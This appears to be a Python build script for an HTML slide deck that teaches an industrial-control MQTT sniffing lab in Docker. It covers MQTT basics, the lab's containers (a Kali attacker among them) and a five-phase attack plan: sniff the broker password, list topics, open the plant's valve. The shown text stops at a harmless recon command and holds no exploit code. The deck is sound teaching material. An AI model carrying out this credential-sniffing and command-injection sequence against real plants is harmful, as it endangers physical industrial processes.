#!/usr/bin/env python3
"""Builds the ics-demo slide deck as a single self-contained HTML file.
Fonts and the logo are base64-embedded, so the page renders offline and identically."""
import base64
import re
from pathlib import Path

HERE = Path(__file__).parent
FONTS = HERE / "fonts"

def b64(p): return base64.b64encode(Path(p).read_bytes()).decode()

AVATAR = f"data:image/jpeg;base64,{b64(HERE/'avatar.jpg')}"

FONT_FACE = ""
for fam, weight, file in [
    ("Plex Sans", 400, "plex-sans-400.woff2"), ("Plex Sans", 600, "plex-sans-600.woff2"),
    ("Plex Sans", 700, "plex-sans-700.woff2"),
    ("Plex Mono", 400, "plex-mono-400.woff2"), ("Plex Mono", 600, "plex-mono-600.woff2"),
]:
    FONT_FACE += (f"@font-face{{font-family:'{fam}';font-weight:{weight};font-style:normal;"
                  f"src:url(data:font/woff2;base64,{b64(FONTS/file)}) format('woff2')}}\n")

CUP = '''<svg viewBox="0 0 120 120" xmlns="http://www.w3.org/2000/svg">
<path d="M60 8 C60 8 50 22.5 50 30.5 a10 10 0 0 0 20 0 C70 22.5 60 8 60 8 Z" fill="#e5534b"/>
<g fill="none" stroke="#8b949e" stroke-width="3.4" stroke-linecap="round" stroke-linejoin="round">
<path d="M17 54 H103"/><path d="M20 54 C23 78 41 89 60 89 C79 89 97 78 100 54"/>
<path d="M20 57 C9 57 4 50 8 45 C11 41.5 17 44 19 49.5"/><path d="M100 57 C111 57 116 50 112 45 C109 41.5 103 44 101 49.5"/>
<path d="M60 89 V100"/><path d="M45 106 C50 100 70 100 75 106 Z"/></g>
<g fill="none" stroke="#8b949e" stroke-width="2.6" stroke-linejoin="round">
<path d="M30 68 Q42.5 57.5 55 68 Q42.5 78.5 30 68 Z"/><path d="M65 68 Q77.5 57.5 90 68 Q77.5 78.5 65 68 Z"/></g>
<circle cx="42.5" cy="68" r="5" fill="#e5534b"/><circle cx="77.5" cy="68" r="5" fill="#3fb950"/></svg>'''

CSS = f"""
{FONT_FACE}
*{{margin:0;padding:0;box-sizing:border-box}}
@page{{size:1280px 720px;margin:0}}
html,body{{margin:0}}
:root{{--bg:#F7F5EF;--ink:#1A1A1A;--mut:#1A1A1A;--faint:#1A1A1A;--yellow:#FFE066;
--red:#B3121B;--green:#0B6B2E;--dark:#1C1C1A}}
body{{font-family:'Plex Sans',Arial,sans-serif;color:var(--ink)}}
.slide{{position:relative;width:1280px;height:720px;background:var(--bg);color:var(--ink);
padding:60px 72px;page-break-after:always;overflow:hidden;
-webkit-print-color-adjust:exact;print-color-adjust:exact}}
.slide:last-child{{page-break-after:auto}}
h1{{font-weight:700;font-size:34px;letter-spacing:-.4px;margin-bottom:30px}}
.kicker{{display:flex;align-items:center;gap:11px;margin:0 0 12px;font-size:14px;font-weight:700;letter-spacing:.11em;text-transform:uppercase;color:var(--mut)}}
.kicker::before{{content:"";width:22px;height:3px;border-radius:2px;background:var(--red);flex:none}}
.kicker + h1{{margin-top:0}}
p,li{{font-size:22px;line-height:1.5}}
.mut{{color:var(--mut)}} .faint{{color:var(--faint)}}
.mono{{font-family:'Plex Mono',monospace}}
.lead{{font-size:23px;margin-bottom:18px}}
.code{{font-family:'Plex Mono',monospace;font-size:26px;line-height:1.62;margin:6px 0}}
.code.sm{{font-size:21px;line-height:1.6}}
.hl{{background:var(--yellow);border-radius:4px;padding:1px 5px}}
.rd{{color:var(--red)}} .gn{{color:var(--green)}} .bd{{font-weight:600}}
.cmt{{color:var(--mut);font-style:italic}}
.box{{background:#EDEAE1;border-radius:10px;padding:26px 30px;margin:10px 0 26px}}
table{{width:100%;border-collapse:collapse;margin:8px 0 18px}}
th{{text-align:left;font-weight:700;font-size:21px;padding:13px 16px;
border-top:2px solid var(--ink);border-bottom:1.5px solid var(--ink)}}
td{{font-size:21px;padding:13px 16px;border-bottom:1px solid #D7D3C8;vertical-align:top}}
tbody tr:last-child td{{border-bottom:2px solid var(--ink)}}
ul{{list-style:none}} .blist li{{position:relative;padding-left:28px;margin-bottom:16px;font-size:22px}}
.blist li:before{{content:"";position:absolute;left:4px;top:11px;width:8px;height:8px;
border-radius:50%;background:var(--ink)}}
.note{{color:var(--mut);font-size:18px;line-height:1.5;margin-top:8px;position:relative;padding-left:19px}}
.note::before{{content:"";position:absolute;left:1px;top:11px;width:5px;height:5px;border-radius:50%;background:var(--mut);opacity:.5}}
.gloss{{display:flex;align-items:flex-start;gap:12px;margin-top:14px;color:var(--mut);font-size:18px;line-height:1.55}}
.deftag{{display:inline-flex;align-items:center;gap:6px;flex:none;background:#EDEAE1;border-radius:6px;padding:3px 10px;font-size:13px;font-weight:700;letter-spacing:.05em;text-transform:uppercase;color:var(--mut);margin-top:1px}}
.deftag svg{{width:15px;height:15px;color:var(--ink);opacity:.85}}
.gloss .terms{{display:flex;flex-direction:column;gap:5px}}
.gloss .dfn{{font-weight:600;color:var(--ink)}}
.keyrow{{display:flex;align-items:flex-start;gap:20px;margin:12px 0}}
.chip{{font-family:'Plex Mono',monospace;background:var(--yellow);border-radius:5px;
padding:3px 9px;font-size:19px;white-space:nowrap;min-width:150px;text-align:center}}
.keyrow .t{{font-size:20px;padding-top:3px}}
.foot{{position:absolute;left:72px;right:72px;bottom:30px;display:flex;
justify-content:space-between;align-items:center}}
.ref{{font-family:'Plex Mono',monospace;font-size:15px;color:var(--faint)}}
.pg{{display:flex;align-items:center;gap:8px;color:var(--faint);font-size:18px}}
.pg svg{{width:26px;height:26px}}
.brand{{display:flex;align-items:center;gap:14px;margin-bottom:40px}}
.brand svg{{width:40px;height:40px}} .brand span{{font-weight:700;font-size:24px}}
.huge{{font-weight:700;font-size:120px;line-height:1;letter-spacing:-3px;margin:30px 0}}
.tag{{background:var(--yellow);border-radius:14px;padding:6px 26px;display:inline-block}}
.author{{position:absolute;right:72px;bottom:112px;display:flex;align-items:center;gap:16px}}
.author .atxt{{text-align:right}}
.author .n{{font-weight:600;font-size:22px}} .author .u{{color:var(--mut);font-size:18px;font-family:'Plex Mono',monospace}}
.author .avatar{{width:64px;height:64px;border-radius:50%;object-fit:cover;flex:none}}
.repo{{position:absolute;left:72px;bottom:60px;font-family:'Plex Mono',monospace;color:var(--faint);font-size:18px}}
.hash{{font-family:'Plex Mono',monospace;font-weight:600;font-size:40px;color:var(--mut);margin-top:10px}}
.titleart{{position:absolute;right:104px;top:120px;width:300px}}
.titleart svg{{width:100%;height:auto;display:block}}
.archfig{{display:flex;justify-content:center;margin-top:2px}}
.archimg{{display:block;width:100%;max-width:1040px;height:auto}}
.phases{{display:flex;align-items:center;justify-content:space-between;gap:4px;margin-top:56px}}
.phase{{display:flex;flex-direction:column;align-items:center;text-align:center;flex:1}}
.pname{{font-weight:700;font-size:24px;margin-bottom:20px}}
.picon{{width:76px;height:76px;margin-bottom:20px}}
.picon svg{{width:100%;height:100%;display:block}}
.pdesc{{font-size:18.5px}}
.term{{background:#1b1a17;border-radius:10px;overflow:hidden;margin:18px 0 22px;box-shadow:0 7px 22px rgba(0,0,0,.20)}}
.termbar{{background:#2a2824;height:32px;display:flex;align-items:center;gap:8px;padding:0 15px}}
.termbar i{{width:11px;height:11px;border-radius:50%;display:block}}
.termbar i:nth-child(1){{background:#ec6a5e}} .termbar i:nth-child(2){{background:#f4bf4f}} .termbar i:nth-child(3){{background:#61c554}}
.termbody{{margin:0;padding:18px 22px;font-family:'Plex Mono',monospace;font-size:15px;line-height:1.55;color:#e8e5dc;white-space:pre;overflow-x:auto}}
.termbody .cmd{{color:#9fe0a0}} .termbody .dim{{color:#8f8b7e}}
.termbody .thl{{background:#FFE066;color:#1a1a1a;border-radius:3px;padding:1px 5px;font-weight:600}}
.parrow{{color:#bcb7a8;font-size:34px;font-weight:300;padding:0 2px}}
/* dark closing slide */
.slide.dark{{background:var(--dark);color:#EDEDE8}}
.dark h1{{color:#fff;font-size:92px}} .dark .mut{{color:#9A9A95}}
.dark .foot .ref,.dark .pg{{color:#7A7A75}}
.arrow{{color:var(--mut)}} .ok{{color:var(--green);font-weight:700}} .bad{{color:var(--red);font-weight:700}}
"""

# The Mithridates eye watching the wire: it reads a packet whose password (red dots) is exposed.
# Symmetric emblem — one packet each side of the one being read, the eye centred above.
ART = '''<svg viewBox="0 0 300 172" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
<line x1="22" y1="138" x2="278" y2="138" stroke="#1A1A1A" stroke-width="5" stroke-dasharray="2 11" stroke-linecap="round"/>
<rect x="44" y="125" width="26" height="26" rx="5" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<rect x="230" y="125" width="26" height="26" rx="5" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<rect x="126" y="119" width="48" height="40" rx="6" fill="#FFE066" stroke="#1A1A1A" stroke-width="3.5"/>
<circle cx="137" cy="139" r="3.8" fill="#B3121B"/><circle cx="150" cy="139" r="3.8" fill="#B3121B"/><circle cx="163" cy="139" r="3.8" fill="#B3121B"/>
<line x1="150" y1="117" x2="150" y2="92" stroke="#1A1A1A" stroke-width="3" stroke-dasharray="2 7" stroke-linecap="round"/>
<path d="M66 58 Q150 8 234 58 Q150 108 66 58 Z" fill="#F7F5EF" stroke="#1A1A1A" stroke-width="7"/>
<circle cx="150" cy="58" r="19" fill="#B3121B"/>
<circle cx="150" cy="58" r="7.5" fill="#1A1A1A"/>
</svg>'''

# publish / broker / subscribe, for the "what is MQTT?" slide
MQTT_FIG = '''<svg viewBox="0 0 1040 226" xmlns="http://www.w3.org/2000/svg" style="width:100%;height:auto;margin:8px 0 4px" font-family="Plex Sans,Arial">
<defs><marker id="mah" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="9" markerHeight="9" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
<line x1="140" y1="116" x2="466" y2="116" stroke="#1A1A1A" stroke-width="3" stroke-dasharray="2 8" stroke-linecap="round" marker-end="url(#mah)"/>
<line x1="568" y1="102" x2="838" y2="65" stroke="#1A1A1A" stroke-width="3" stroke-dasharray="2 8" stroke-linecap="round" marker-end="url(#mah)"/>
<line x1="568" y1="132" x2="838" y2="161" stroke="#1A1A1A" stroke-width="3" stroke-dasharray="2 8" stroke-linecap="round" marker-end="url(#mah)"/>
<rect x="104" y="94" width="13" height="42" rx="6.5" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/>
<rect x="107.5" y="106" width="6" height="32" rx="3" fill="#1A1A1A"/>
<circle cx="110.5" cy="142" r="10" fill="#1A1A1A"/>
<line x1="120" y1="102" x2="127" y2="102" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<line x1="120" y1="110" x2="127" y2="110" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<line x1="120" y1="118" x2="127" y2="118" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<text x="110" y="180" text-anchor="middle" font-weight="700" font-size="21" fill="#1A1A1A">sensor</text>
<text x="110" y="200" text-anchor="middle" font-family="Plex Mono,monospace" font-size="14" fill="#1A1A1A">publisher</text>
<rect x="484" y="90" width="72" height="27" rx="5" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<circle cx="496" cy="103.5" r="2.6" fill="#1A1A1A"/>
<line x1="530" y1="97" x2="530" y2="110" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<line x1="536" y1="97" x2="536" y2="110" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<line x1="542" y1="97" x2="542" y2="110" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<rect x="484" y="119" width="72" height="27" rx="5" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<circle cx="496" cy="132.5" r="2.6" fill="#1A1A1A"/>
<line x1="530" y1="126" x2="530" y2="139" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<line x1="536" y1="126" x2="536" y2="139" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<line x1="542" y1="126" x2="542" y2="139" stroke="#1A1A1A" stroke-width="2" stroke-linecap="round"/>
<text x="520" y="180" text-anchor="middle" font-weight="700" font-size="22" fill="#1A1A1A">broker</text>
<text x="520" y="200" text-anchor="middle" font-family="Plex Mono,monospace" font-size="14" fill="#1A1A1A">e.g. Mosquitto, HiveMQ, …</text>
<rect x="850" y="44" width="22" height="40" rx="5" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/>
<line x1="856" y1="49" x2="866" y2="49" stroke="#1A1A1A" stroke-width="1.8" stroke-linecap="round"/>
<circle cx="861" cy="80" r="1.6" fill="#1A1A1A"/>
<text x="884" y="58" font-weight="700" font-size="19" fill="#1A1A1A">phone</text>
<text x="884" y="77" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">subscriber</text>
<rect x="849" y="150" width="33" height="22" rx="2.5" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.5"/>
<polygon points="845,174 886,174 892,182 839,182" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.5" stroke-linejoin="round"/>
<text x="900" y="166" font-weight="700" font-size="19" fill="#1A1A1A">laptop</text>
<text x="900" y="185" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">subscriber</text>
<rect x="296" y="104" width="24" height="24" rx="5" fill="#FFE066" stroke="#1A1A1A" stroke-width="3"/>
<text x="308" y="92" text-anchor="middle" font-size="15" fill="#1A1A1A">publish</text>
<text x="308" y="150" text-anchor="middle" font-family="Plex Mono,monospace" font-size="14" fill="#1A1A1A">temperature</text>
<text x="690" y="66" text-anchor="middle" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">temperature</text>
<text x="688" y="168" text-anchor="middle" font-family="Plex Mono,monospace" font-size="13" fill="#1A1A1A">temperature</text>
</svg>'''

# C4 level 2 — the containers and the one attacker on the same network
# The official house-style C2 figure (docs/c2-containers.svg), inlined. Width/height
# are stripped so it scales to the slide; run docs/diagrams.py to regenerate it.
_c2 = (HERE.parent / "c2-containers.svg").read_text(encoding="utf-8")
_c2 = _c2.replace('<polyline points="56,132 1044,132" fill="none" stroke="#C6C6C6" stroke-width="1"/>', '', 1)
_c2 = _c2.replace('viewBox="0 0 1100 674"', 'viewBox="0 114 1100 486"', 1)
_c2 = _c2.replace('width="1100" height="674"', 'width="1100" height="486"', 1)
# Drop the figure's own white canvas and tint the network box, so it sits on the slide's bg.
_c2 = _c2.replace('<rect width="1100" height="674" fill="#FFFFFF"/>', '', 1)
_c2 = _c2.replace('<rect x="60" y="160" width="980" height="358" fill="#FFFFFF" stroke="#161616" stroke-width="2"/>',
                  '<rect x="60" y="160" width="980" height="358" fill="#F7F5EF" stroke="#161616" stroke-width="2"/>', 1)
# The official C2 figure, exactly as the README shows it (white background kept).
ARCH_FIG = ('<img class="archimg" alt="Container diagram for ics-demo" '
            f'src="data:image/svg+xml;base64,{base64.b64encode(_c2.encode()).decode()}">')

slides = []
_pageno = [0]
def slide(body, ref="", page=None, cls=""):
    """page not None -> the slide carries an auto-incrementing number (the title has none)."""
    foot = ""
    if page is not None:
        _pageno[0] += 1
        foot = (f'<div class="foot"><div class="ref">{ref}</div>'
                f'<div class="pg">{_pageno[0]} {CUP}</div></div>')
    slides.append(f'<section class="slide {cls}">{body}{foot}</section>')

# ---- 0 TITLE ----
slide(f'''
<div class="brand">{CUP}<span>Mithridates</span></div>
<div class="huge">MQTT <span class="tag">sniffing</span></div>
<div class="titleart">{ART}</div>
<div class="hash">#ics-demo</div>
<div class="author"><div class="atxt"><div class="n">Nemanja Petrović</div><div class="u">github.com/nemanjaASE</div></div><img class="avatar" src="{AVATAR}" alt=""></div>
<div class="repo">github.com/nemanjaASE/mithridates</div>
''', cls="title")

# ---- What is MQTT? (for newcomers) ----
slide(f'''<h1>First, what is MQTT?</h1>
<p class="lead">MQTT is the <span class="hl">lightweight messaging protocol</span> most sensors and industrial devices speak. No client talks to another directly; everything passes through a <span class="hl">central broker</span>.</p>
{MQTT_FIG}
<p class="note">A client is usually <span class="bd">both at once</span>: the SCADA console publishes commands and subscribes to the plant's state, while the plant does the opposite.</p>
<p class="note">It runs over plain TCP on port <span class="mono">1883</span>, or encrypted with TLS on port <span class="mono">8883</span>.</p>
<p class="note">New to MQTT? Its home has a short intro and the full spec: <a href="https://mqtt.org/" class="mono" style="color:inherit;text-decoration:underline">mqtt.org</a>.</p>''',
ref="mqtt.org", page=1)

# ---- MQTT vs HTTP ----
slide('''<h1>MQTT vs HTTP</h1>
<p class="lead">Both ride on top of TCP/IP, but they are built for very different jobs:</p>
<table><thead><tr><th></th><th>HTTP (the familiar one)</th><th>MQTT (here)</th></tr></thead><tbody>
<tr><td class="bd">In the TCP/IP stack</td><td>application layer, over TCP <span class="mono">80 / 443</span></td><td>application layer, over TCP <span class="mono">1883 / 8883</span></td></tr>
<tr><td class="bd">Conversation</td><td>request &rarr; response, then done</td><td>one long-lived connection, publish / subscribe</td></tr>
<tr><td class="bd">In the middle</td><td>the client talks to the server</td><td>everything goes through a <span class="bd">broker</span></td></tr>
</tbody></table>
<p class="note" style="font-size:21px;margin-top:56px">Why is HTTP request then response? MDN's HTTP overview explains the model: <a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Overview" class="mono" style="color:inherit;text-decoration:underline">developer.mozilla.org/HTTP</a>.</p>''',
ref="mqtt.org", page=1)

# ---- 1 Getting started ----
slide('''<h1>Getting started</h1>
<div class="box code">git clone https://github.com/nemanjaASE/mithridates.git<br>
cd mithridates/demos/ics-demo<br>
docker compose up -d --build</div>
<p class="note">You need Git and Docker, nothing else.</p>
<p class="note">Four containers start: the broker, the plant, the SCADA console and the Kali attacker.</p>
<p class="note">Unlike the other demos, there is no web page to open. This is a <span class="bd">network attack lab</span>. The whole stack runs on an internal Docker network, and the attack plays out directly on the wire.</p>''',
ref="demos/ics-demo", page=1)

# ---- 2 Four containers ----
slide('''<h1>Who's on the network.</h1>
<p class="lead">Four containers share <span class="hl">one internal network</span>:</p>
<table><thead><tr><th>Container</th><th>What it is</th><th>Its role</th></tr></thead><tbody>
<tr><td class="mono">ics-broker</td><td>Eclipse Mosquitto</td><td>carries every message</td></tr>
<tr><td class="mono">ics-plant</td><td>the digital twin</td><td>obeys commands, reports its state</td></tr>
<tr><td class="mono">ics-scada</td><td>a stand-in SCADA console</td><td>sends the commands</td></tr>
<tr><td class="mono">ics-attacker</td><td>Kali Linux</td><td><span class="rd bd">the intruder</span>: listens in, then attacks</td></tr>
</tbody></table>''',
ref="compose.yaml", page=2)

# ---- Architecture (C4 level 2 — containers) ----
slide(f'''<h1>Container diagram for ics-demo</h1>
<div class="archfig">{ARCH_FIG}</div>''',
ref="compose.yaml", page=2, cls="archslide")

# ---- 3 Meet the digital twin ----
PLANT_FIG = '''<svg viewBox="0 0 1040 292" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:980px;height:auto;margin:14px auto 2px" font-family="Plex Sans,Arial"><defs><marker id="pfa" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="9" markerHeight="9" markerUnits="userSpaceOnUse" orient="auto"><path d="M0 1 L9 5 L0 9 Z" fill="#1A1A1A"/></marker></defs>
<text x="70" y="118" text-anchor="middle" font-size="14.5" fill="#1A1A1A">raw water in</text>
<line x1="30" y1="150" x2="92" y2="150" stroke="#1A1A1A" stroke-width="7" stroke-linecap="butt"/>
<polygon points="92,134 92,166 110,150" fill="#1A1A1A"/><polygon points="128,134 128,166 110,150" fill="#1A1A1A"/><line x1="110" y1="150" x2="110" y2="126" stroke="#1A1A1A" stroke-width="4"/><line x1="99" y1="124" x2="121" y2="124" stroke="#1A1A1A" stroke-width="4" stroke-linecap="round"/>
<line x1="128" y1="150" x2="180" y2="150" stroke="#1A1A1A" stroke-width="7" stroke-linecap="butt"/>
<rect x="183" y="168" width="114" height="50" rx="6" fill="#B7D3E6"/><rect x="180" y="90" width="120" height="130" rx="10" fill="none" stroke="#1A1A1A" stroke-width="3"/><text x="240" y="200" text-anchor="middle" font-size="18" font-weight="700" fill="#1A1A1A">40%</text><text x="240" y="244" text-anchor="middle" font-size="15.5" fill="#1A1A1A">blending tank</text>
<line x1="300" y1="150" x2="350" y2="150" stroke="#1A1A1A" stroke-width="7" stroke-linecap="butt" marker-end="url(#pfa)"/>
<rect x="350" y="118" width="96" height="64" rx="10" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/><circle cx="382" cy="150" r="14" fill="none" stroke="#1A1A1A" stroke-width="2.6"/><polygon points="377,143 377,157 390,150" fill="#1A1A1A"/><circle cx="414" cy="150" r="14" fill="none" stroke="#1A1A1A" stroke-width="2.6"/><polygon points="409,143 409,157 422,150" fill="#1A1A1A"/><rect x="354" y="196" width="88" height="20" rx="3" fill="#FFE066"/><text x="398" y="211" text-anchor="middle" font-size="14.5" font-weight="700" fill="#1A1A1A">pumps &#215;2</text>
<line x1="446" y1="150" x2="500" y2="150" stroke="#1A1A1A" stroke-width="7" stroke-linecap="butt" marker-end="url(#pfa)"/>
<rect x="500" y="118" width="170" height="64" rx="10" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="3"/><g stroke="#1A1A1A" stroke-width="2.2">
<rect x="512" y="128" width="40" height="44" rx="2" fill="#F2EEE3"/><line x1="518" y1="139" x2="546" y2="139"/><line x1="518" y1="150" x2="546" y2="150"/><line x1="518" y1="161" x2="546" y2="161"/>
<rect x="565" y="128" width="40" height="44" rx="2" fill="#F2EEE3"/><line x1="571" y1="139" x2="599" y2="139"/><line x1="571" y1="150" x2="599" y2="150"/><line x1="571" y1="161" x2="599" y2="161"/>
<rect x="618" y="128" width="40" height="44" rx="2" fill="#F2EEE3"/><line x1="624" y1="139" x2="652" y2="139"/><line x1="624" y1="150" x2="652" y2="150"/><line x1="624" y1="161" x2="652" y2="161"/></g>
<text x="585" y="211" text-anchor="middle" font-size="14.5" font-weight="700" fill="#1A1A1A">3 filters</text>
<line x1="670" y1="150" x2="720" y2="150" stroke="#1A1A1A" stroke-width="7" stroke-linecap="butt" marker-end="url(#pfa)"/>
<rect x="723" y="142" width="114" height="76" rx="6" fill="#B7D3E6"/><rect x="720" y="90" width="120" height="130" rx="10" fill="none" stroke="#1A1A1A" stroke-width="3"/><text x="780" y="186" text-anchor="middle" font-size="18" font-weight="700" fill="#1A1A1A">60%</text><text x="780" y="244" text-anchor="middle" font-size="15.5" fill="#1A1A1A">filtered tank</text><text x="780" y="263" text-anchor="middle" font-size="14" fill="#0B6B2E">purity 99.5%</text>
<text x="945" y="138" text-anchor="middle" font-size="14.5" fill="#1A1A1A">to demand</text>
<line x1="840" y1="150" x2="1008" y2="150" stroke="#1A1A1A" stroke-width="7" stroke-linecap="butt" marker-end="url(#pfa)"/>
<rect x="68" y="232" width="86" height="20" rx="3" fill="#FFE066"/><text x="111" y="247" text-anchor="middle" font-size="14.5" font-weight="700" fill="#1A1A1A">inlet valve</text></svg>'''

slide(f'''<h1>Inside the digital twin.</h1>
<p class="lead"><span class="mono">ics-plant</span> is a simplified, simulated water line. Raw water enters through the <span class="hl">inlet valve</span>, two <span class="hl">pumps</span> push it through three filters, and the clean water collects in a second tank. The twin just tracks these levels and states, and republishes them as MQTT topics.</p>
{PLANT_FIG}''',
ref="app/plant/twin.py", page=2)

# ---- 3b What a real SCADA system is ----
SCADA_FIG = '''<svg viewBox="0 0 1040 376" xmlns="http://www.w3.org/2000/svg" style="display:block;width:100%;max-width:880px;height:auto;margin:8px auto 0" font-family="Plex Sans,Arial">
<text x="340" y="26" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">A real SCADA system</text>
<text x="850" y="26" text-anchor="middle" font-size="16" font-weight="700" fill="#1A1A1A">In this lab</text>
<rect x="690" y="36" width="320" height="330" rx="12" fill="none" stroke="#6b675c" stroke-width="1.8" stroke-dasharray="6 6"/>
LEVEL0LEVEL1LEVEL2LEVEL3</svg>'''


def _scada_level(i, name, ex, tag, sub):
    y = 44 + i * 82
    my = y + 34
    o = (f'<rect x="20" y="{y}" width="640" height="68" rx="10" fill="#FFFFFF" stroke="#1A1A1A" stroke-width="2.6"/>'
         f'<text x="40" y="{y+30}" font-size="20" font-weight="700" fill="#1A1A1A">{name}</text>'
         f'<text x="40" y="{y+54}" font-size="15.5" fill="#6b675c">{ex}</text>'
         f'<line x1="660" y1="{my}" x2="700" y2="{my}" stroke="#6b675c" stroke-width="2"/>'
         f'<rect x="700" y="{y+8}" width="300" height="52" rx="6" fill="#FFE066"/>'
         f'<text x="716" y="{y+32}" font-family="Plex Mono,monospace" font-size="19" font-weight="700" fill="#1A1A1A">{tag}</text>'
         f'<text x="716" y="{y+51}" font-size="14" fill="#5c5848">{sub}</text>')
    return o


SCADA_FIG = SCADA_FIG.replace("LEVEL0", _scada_level(0, "Supervisory &amp; HMI", "operator screens, SCADA server, historian", "ics-scada", "stand-in console (no server / historian)"))
SCADA_FIG = SCADA_FIG.replace("LEVEL1", _scada_level(1, "Communication", "Modbus, DNP3, OPC-UA, MQTT", "ics-broker", "MQTT message bus"))
SCADA_FIG = SCADA_FIG.replace("LEVEL2", _scada_level(2, "Control", "PLC / RTU run the control logic", "ics-plant", "digital twin, simulated"))
SCADA_FIG = SCADA_FIG.replace("LEVEL3", _scada_level(3, "Field &amp; process", "sensors, pumps, valves, the water itself", "ics-plant", "digital twin, simulated"))

slide(f'''<h1>What a real SCADA system is.</h1>
<p class="lead">SCADA is a <span class="hl">whole system, not one program</span>: layers from the operator's screen down to the pumps in the field. The lab recreates what the attack needs and simulates the rest.</p>
{SCADA_FIG}
<p class="note" style="margin-top:10px">A real plant also has a dedicated SCADA server, a historian, and real <span class="mono">PLC</span> / <span class="mono">RTU</span> hardware in the field. The lab leaves those out, so <span class="mono">ics-scada</span> is a <span class="bd">stand-in for the operator console</span>, not a full SCADA system.</p>
<p class="note" style="font-size:20px">A visual walk through these layers: <span class="bd">What is SCADA?</span>, <a href="https://www.inductiveautomation.com/resources/article/what-is-scada" class="mono" style="color:inherit;text-decoration:underline">inductiveautomation.com/what-is-scada</a>.</p>''',
ref="app/scada/__main__.py", page=2)

PHASES ='<div class="phases"><div class="phase"><div class="pname">Recon</div><div class="picon"><svg viewBox="0 0 52 52"><circle cx="26" cy="26" r="18" fill="none" stroke="#1A1A1A" stroke-width="2.6"/><circle cx="26" cy="26" r="10" fill="none" stroke="#1A1A1A" stroke-width="2.6"/><circle cx="26" cy="26" r="2.4" fill="#1A1A1A"/><line x1="26" y1="26" x2="41" y2="15" stroke="#1A1A1A" stroke-width="2.6" stroke-linecap="round"/><circle cx="37" cy="18" r="3.4" fill="#B3121B"/></svg></div><div class="pdesc">find the broker</div></div><div class="parrow">&rarr;</div><div class="phase"><div class="pname">Identify</div><div class="picon"><svg viewBox="0 0 52 52"><path d="M9 11 H43 a5 5 0 0 1 5 5 V30 a5 5 0 0 1 -5 5 H25 L16 44 V35 H9 a5 5 0 0 1 -5 -5 V16 a5 5 0 0 1 5 -5 Z" fill="none" stroke="#1A1A1A" stroke-width="2.6" stroke-linejoin="round"/><circle cx="18" cy="23" r="2.4" fill="#1A1A1A"/><circle cx="26" cy="23" r="2.4" fill="#1A1A1A"/><circle cx="34" cy="23" r="2.4" fill="#1A1A1A"/></svg></div><div class="pdesc">it speaks MQTT</div></div><div class="parrow">&rarr;</div><div class="phase"><div class="pname">Sniff</div><div class="picon"><svg viewBox="0 0 52 52"><line x1="5" y1="44" x2="47" y2="44" stroke="#1A1A1A" stroke-width="2.6" stroke-dasharray="2 5" stroke-linecap="round"/><path d="M10 22 Q26 8 42 22 Q26 36 10 22 Z" fill="#ffffff" stroke="#1A1A1A" stroke-width="2.6"/><circle cx="26" cy="22" r="5.5" fill="#B3121B"/><line x1="26" y1="30" x2="26" y2="42" stroke="#1A1A1A" stroke-width="2.4" stroke-dasharray="2 4" stroke-linecap="round"/></svg></div><div class="pdesc">steal the password</div></div><div class="parrow">&rarr;</div><div class="phase"><div class="pname">Enumerate</div><div class="picon"><svg viewBox="0 0 52 52"><rect x="7" y="11" width="5.4" height="5.4" rx="1.2" fill="#1A1A1A"/><rect x="7" y="23.3" width="5.4" height="5.4" rx="1.2" fill="#1A1A1A"/><rect x="7" y="35.6" width="5.4" height="5.4" rx="1.2" fill="#1A1A1A"/><line x1="19" y1="13.7" x2="45" y2="13.7" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/><line x1="19" y1="26" x2="45" y2="26" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/><line x1="19" y1="38.3" x2="45" y2="38.3" stroke="#1A1A1A" stroke-width="3" stroke-linecap="round"/></svg></div><div class="pdesc">list all topics</div></div><div class="parrow">&rarr;</div><div class="phase"><div class="pname">Attack</div><div class="picon"><svg viewBox="0 0 52 52"><path d="M30 4 L13 29 L24 29 L21 48 L39 22 L28 22 Z" fill="#B3121B" stroke="#B3121B" stroke-width="2" stroke-linejoin="round"/></svg></div><div class="pdesc">open the valve</div></div></div>'

# ---- 4 Attach + phases ----
slide(f'''<h1>Attach to the attacker's box.</h1>
<div class="box code">docker compose exec ics-attacker bash</div>
<p class="lead">From there, the attack runs in five phases:</p>
{PHASES}''',
ref="attacker/scripts/run-attack.sh", page=4)

# ---- 5z Step 0: find our own address ----
slide('''<div class="kicker">Phase 1 &middot; Recon</div><h1>Where are we?</h1>
<p class="lead">Before scanning anything, the attacker asks the simplest question: what is my own address on this network?</p>
<div class="code">ip -4 addr show eth0</div>
<div class="box code sm">inet <span class="hl">172.18.0.5</span>/16 brd 172.18.255.255 scope global eth0</div>
<p class="note">Our box sits at <span class="mono">172.18.0.5</span>, so the broker and the other containers are neighbours on the same <span class="mono">172.18.x</span> network.</p>
